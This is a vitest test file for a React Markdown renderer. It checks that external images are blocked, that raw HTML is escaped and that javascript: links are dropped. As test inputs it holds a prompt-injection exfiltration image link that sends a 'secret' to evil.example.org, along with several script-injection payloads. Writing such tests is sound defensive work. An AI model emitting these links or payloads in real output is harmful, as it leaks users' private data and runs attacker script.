import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Markdown } from "@/components/markdown";

const html = (md: string) => renderToStaticMarkup(createElement(Markdown, null, md));

describe("Markdown rendering", () => {
  it("doesn't load images from other sites until asked", () => {
    const out = html("![diagram](https://tracker.example.net/pixel.png?uid=42)");
    expect(out).not.toContain("<img");
    expect(out).not.toContain("tracker.example.net/pixel");
    expect(out).toContain("Load image from tracker.example.net");
    expect(out).toContain("diagram");
  });
  it("doesn't leak text placed in an image address (AI prompt-injection exfiltration)", () => {
    const out = html("![x](https://evil.example.org/log?secret=my%20private%20note)");
    expect(out).not.toContain("<img");
    expect(out).not.toContain("secret=");
  });
  it("shows images from this site normally, without a referrer", () => {
    const out = html("![ok](/avatars/abc)");
    expect(out).toContain('<img src="/avatars/abc"');
    expect(out).toContain('referrerPolicy="no-referrer"');
  });
  it("shows raw HTML as plain text, never as elements", () => {
    const out = html("<script>alert(1)</script> <img src=x onerror=alert(1)>");
    expect(out).not.toContain("<script");
    expect(out).not.toContain("<img");
    expect(out).toContain("&lt;script&gt;"); // escaped, so inert
  });
  it("drops script addresses from links", () => {
    const out = html("[click](javascript:alert(1)) and [ok](https://example.com)");
    expect(out).not.toContain("javascript:");
    expect(out).toContain('href="https://example.com"');
    expect(out).toContain('rel="noopener noreferrer nofollow"');
  });
});
